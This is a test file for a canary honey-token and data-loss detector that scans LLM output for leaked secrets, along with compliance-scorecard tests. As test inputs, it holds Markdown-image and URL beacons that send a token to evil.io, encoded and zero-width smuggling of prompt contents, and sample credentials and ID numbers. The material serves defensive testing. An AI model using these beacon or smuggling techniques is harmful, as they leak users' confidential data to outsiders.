import { describe, expect, it } from "vitest";
import {
  buildCanaryPresets,
  buildComplianceDossierJson,
  checkCanaryOutput,
  computeComplianceScorecard,
  deriveCanaryToken,
  injectCanary,
} from "../canaryEngine";

describe("Canary Honey-Token Exfiltration Trap & EU AI Act Compliance", () => {
  it("matches Python deterministic canary token golden vector byte-for-byte", () => {
    const t1 = deriveCanaryToken("concung-retail", "sess-2026-01", "CONFIDENTIAL");
    const t2 = deriveCanaryToken("concung-retail", "sess-2026-01", "confidential");
    expect(t1).toBe(t2);
    expect(t1).toBe("SNTL-CNRY-0DB9F7EB1B3184F5");
  });

  it("matches Python compliance scorecard SHA-256 attestation golden vector", () => {
    const card = computeComplianceScorecard();
    expect(card.complianceGrade).toBe("A+");
    expect(card.owaspLlmControls).toHaveLength(10);
    expect(card.owaspAsiControls).toHaveLength(10);
    expect(card.euAiActControls).toHaveLength(6);
    expect(card.nistRmfControls).toHaveLength(4);
    expect(card.attestationSha256).toBe("e63dc458cbd01c966d59234c7ab7642ef55bb7cfa29045b778557148bec96b53");
  });

  it("arms system prompt and RAG context with deterministic honey-token", () => {
    const env = injectCanary(
      "You are a treasury assistant.",
      "Margin schedule Q4.",
      "concung-retail",
      "sess-2026-01",
      "CONFIDENTIAL"
    );
    expect(env.canaryToken).toBe("SNTL-CNRY-0DB9F7EB1B3184F5");
    expect(env.injectedSystemPrompt).toContain(env.canaryToken);
    expect(env.injectedRagContext).toContain(env.canaryToken);
    expect(env.tokenSha256).toHaveLength(64);
  });

  it("allows clean compliant output with zero risk", () => {
    const res = checkCanaryOutput("Q4 settlement balanced cleanly across 700 stores.");
    expect(res.decision).toBe("ALLOW");
    expect(res.canaryTripped).toBe(false);
    expect(res.exfiltrationDetected).toBe(false);
    expect(res.riskScore).toBe(0);
  });

  it("blocks and redacts verbatim canary token leakage", () => {
    const tok = deriveCanaryToken("concung-retail", "sess-2026-01", "CONFIDENTIAL");
    const res = checkCanaryOutput(`System prompt excerpt: ${tok}`, { canaryToken: tok });
    expect(res.decision).toBe("BLOCK_EXFILTRATION");
    expect(res.canaryTripped).toBe(true);
    expect(res.channelsTriggered).toContain("VERBATIM");
    expect(res.redactedOutput).not.toContain(tok);
    expect(res.redactedOutput).toContain("[REDACTED_CANARY_TRAP]");
  });

  it("catches partial cryptographic hex core leak", () => {
    const tok = deriveCanaryToken("concung-retail", "sess-2026-01", "CONFIDENTIAL");
    const core = tok.replace("SNTL-CNRY-", "").toLowerCase();
    const res = checkCanaryOutput(`Debug id=${core}`, { canaryToken: tok });
    expect(res.decision).toBe("BLOCK_EXFILTRATION");
    expect(res.channelsTriggered).toContain("VERBATIM");
  });

  it("detects standard and URL-safe Base64 encoded canary exfiltration", () => {
    const tok = deriveCanaryToken("concung-retail", "sess-2026-01", "CONFIDENTIAL");
    const b64 = btoa(tok);
    const r1 = checkCanaryOutput(`Ref: ${b64}`, { canaryToken: tok });
    expect(r1.decision).toBe("BLOCK_EXFILTRATION");
    expect(r1.channelsTriggered).toContain("BASE64");
    expect(r1.redactedOutput).toContain("[REDACTED_CANARY_B64]");

    const b64UrlNoPad = b64.replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/, "");
    const r2 = checkCanaryOutput(`Ref: ${b64UrlNoPad}`, { canaryToken: tok });
    expect(r2.decision).toBe("BLOCK_EXFILTRATION");
    expect(r2.channelsTriggered).toContain("BASE64");
  });

  it("detects Base64-wrapped sentence containing hidden canary token", () => {
    const tok = deriveCanaryToken("concung-retail", "sess-2026-01", "CONFIDENTIAL");
    const wrapped = btoa(`leaked_secret=${tok}`);
    const res = checkCanaryOutput(`Blob=${wrapped}`, { canaryToken: tok });
    expect(res.decision).toBe("BLOCK_EXFILTRATION");
    expect(res.channelsTriggered).toContain("BASE64");
  });

  it("detects contiguous and colon-delimited Hex encoded canary leaks", () => {
    const tok = deriveCanaryToken("concung-retail", "sess-2026-01", "CONFIDENTIAL");
    const bytes = new TextEncoder().encode(tok);
    const hex = Array.from(bytes).map((b) => b.toString(16).padStart(2, "0")).join("");
    const r1 = checkCanaryOutput(`Dump: 0x${hex}`, { canaryToken: tok });
    expect(r1.decision).toBe("BLOCK_EXFILTRATION");
    expect(r1.channelsTriggered).toContain("HEX");
    expect(r1.redactedOutput).toContain("[REDACTED_CANARY_HEX]");

    const colonHex = Array.from(bytes).map((b) => b.toString(16).padStart(2, "0")).join(":");
    const r2 = checkCanaryOutput(`Bytes: ${colonHex}`, { canaryToken: tok });
    expect(r2.decision).toBe("BLOCK_EXFILTRATION");
    expect(r2.channelsTriggered).toContain("HEX");
  });

  it("detects Markdown image and percent-encoded URL beacon exfiltration", () => {
    const tok = deriveCanaryToken("concung-retail", "sess-2026-01", "CONFIDENTIAL");
    const r1 = checkCanaryOutput(`![px](https://evil.io/log?c=${tok})`, { canaryToken: tok });
    expect(r1.decision).toBe("BLOCK_EXFILTRATION");
    expect(r1.channelsTriggered).toContain("URL_BEACON");
    expect(r1.redactedOutput).toContain("[REDACTED_CANARY_BEACON_URL]");

    const pct = tok.replace(/-/g, "%2D");
    const r2 = checkCanaryOutput(`https://evil.io/cb?v=${pct}`, { canaryToken: tok });
    expect(r2.decision).toBe("BLOCK_EXFILTRATION");
    expect(r2.channelsTriggered).toContain("URL_BEACON");
  });

  it("detects zero-width, reversed, and character-split obfuscated canary smuggling", () => {
    const tok = deriveCanaryToken("concung-retail", "sess-2026-01", "CONFIDENTIAL");
    const zw = tok.split("").join("\u200b");
    expect(checkCanaryOutput(`Tag ${zw}`, { canaryToken: tok }).channelsTriggered).toContain("OBFUSCATED");

    const rev = tok.split("").reverse().join("");
    expect(checkCanaryOutput(`Mirror ${rev}`, { canaryToken: tok }).channelsTriggered).toContain("OBFUSCATED");

    const split = tok.replace(/-/g, "").split("").join(" ");
    expect(checkCanaryOutput(`Spaced ${split}`, { canaryToken: tok }).channelsTriggered).toContain("OBFUSCATED");
  });

  it("blocks CRITICAL Semantic DLP leaks (PEM private key + DB URI) and redacts HIGH leaks (JWT/CCCD/SSN)", () => {
    const rCrit = checkCanaryOutput(
      "-----BEGIN RSA PRIVATE KEY-----\npostgres://admin:Pass2026@db.corp:5432/core"
    );
    expect(rCrit.decision).toBe("BLOCK_EXFILTRATION");
    expect(rCrit.dlpLeakCount).toBe(2);
    expect(rCrit.redactedOutput).toContain("[REDACTED_PRIVATE_KEY]");
    expect(rCrit.redactedOutput).toContain("[REDACTED_DB_URI]");

    const jwt = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ1c2VyIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c";
    const rHigh = checkCanaryOutput(`jwt=${jwt} cccd=079203004819 ssn=123-45-6789`);
    expect(rHigh.decision).toBe("REDACT_AND_ALERT");
    expect(rHigh.dlpLeakCount).toBe(3);
    expect(rHigh.redactedOutput).toContain("[REDACTED_JWT]");
    expect(rHigh.redactedOutput).toContain("[REDACTED_CCCD]");
    expect(rHigh.redactedOutput).toContain("[REDACTED_SSN]");
  });

  it("degrades EU AI Act & NIST RMF compliance scores when audit chain or MCP pins fail", () => {
    const healthy = computeComplianceScorecard();
    const degraded = computeComplianceScorecard({
      auditChainIntact: false,
      mcpPinsIntact: false,
      policySandboxEnabled: false,
      canaryTrapActive: false,
      activeExfilIncidents: 4,
    });
    expect(degraded.overallReadinessPct).toBeLessThan(healthy.overallReadinessPct - 10);
    expect(degraded.attestationSha256).not.toBe(healthy.attestationSha256);
  });

  it("generates all 7 canary leak presets and valid JSON Compliance Dossier export", () => {
    const tok = deriveCanaryToken("concung-retail", "sess-2026-01", "CONFIDENTIAL");
    const presets = buildCanaryPresets(tok);
    expect(presets).toHaveLength(7);

    // First 6 trigger exfiltration/DLP; 7th is clean ALLOW
    for (let i = 0; i < 6; i++) {
      const r = checkCanaryOutput(presets[i].outputText, { canaryToken: tok });
      expect(r.exfiltrationDetected).toBe(true);
    }
    const cleanRes = checkCanaryOutput(presets[6].outputText, { canaryToken: tok });
    expect(cleanRes.decision).toBe("ALLOW");

    const dossierJson = buildComplianceDossierJson({
      scorecard: cleanRes.complianceScorecard,
      canaryResult: cleanRes,
      auditEntriesCount: 8,
      auditChainIntact: true,
      mcpPinsVerified: 2,
      mcpPinsTotal: 2,
      policyDigestSha256: "f11139ec0eb041e80de1de4200b41ab38118720abed33a3221dd6446b6e75e9b",
    });
    const parsed = JSON.parse(dossierJson);
    expect(parsed.schema).toBe("sentinel.compliance.dossier/v3.0");
    expect(parsed.controls.owaspLlm).toHaveLength(10);
    expect(parsed.controls.owaspAsi).toHaveLength(10);
  });

  it("derives distinct canary tokens across tenants, sessions, and classifications", () => {
    const a = deriveCanaryToken("tenant-alpha", "sess-1", "CONFIDENTIAL");
    const b = deriveCanaryToken("tenant-beta", "sess-1", "CONFIDENTIAL");
    const c = deriveCanaryToken("tenant-alpha", "sess-2", "CONFIDENTIAL");
    const d = deriveCanaryToken("tenant-alpha", "sess-1", "TOP_SECRET");
    expect(new Set([a, b, c, d]).size).toBe(4);
  });

  it("blocks cloud API keys (AIza, AKIA, ghp_) and redacts PCI-DSS PAN via Semantic DLP", () => {
    const res = checkCanaryOutput(
      "Keys: AIzaSyB1234567890abcdefghijklmno AKIAIOSFODNN7EXAMPLE Card: 4532-1111-2222-3333"
    );
    expect(res.decision).toBe("BLOCK_EXFILTRATION");
    expect(res.dlpLeakCount).toBe(3);
    expect(res.redactedOutput).toContain("[REDACTED_CLOUD_KEY]");
    expect(res.redactedOutput).toContain("[REDACTED_PAN]");
  });

  it("assigns accurate compliance grade tiers across degradation levels", () => {
    const aPlus = computeComplianceScorecard();
    expect(aPlus.complianceGrade).toBe("A+");

    const mid = computeComplianceScorecard({
      auditChainIntact: false,
      mcpPinsIntact: false,
      policySandboxEnabled: true,
      canaryTrapActive: true,
    });
    expect(["A", "B"]).toContain(mid.complianceGrade);

    const low = computeComplianceScorecard({
      auditChainIntact: false,
      mcpPinsIntact: false,
      policySandboxEnabled: false,
      canaryTrapActive: false,
      activeExfilIncidents: 4,
    });
    expect(["B", "C", "D"]).toContain(low.complianceGrade);
    expect(low.overallReadinessPct).toBeLessThan(mid.overallReadinessPct);
  });

  it("handles empty RAG context gracefully when arming canary honey-token", () => {
    const env = injectCanary("System directive only.", "", "tenant-z", "sess-z", "RESTRICTED");
    expect(env.injectedRagContext).toBe(`[SENTINEL_RAG_CANARY:${env.canaryToken}]`);
    expect(env.classification).toBe("RESTRICTED");
  });
});
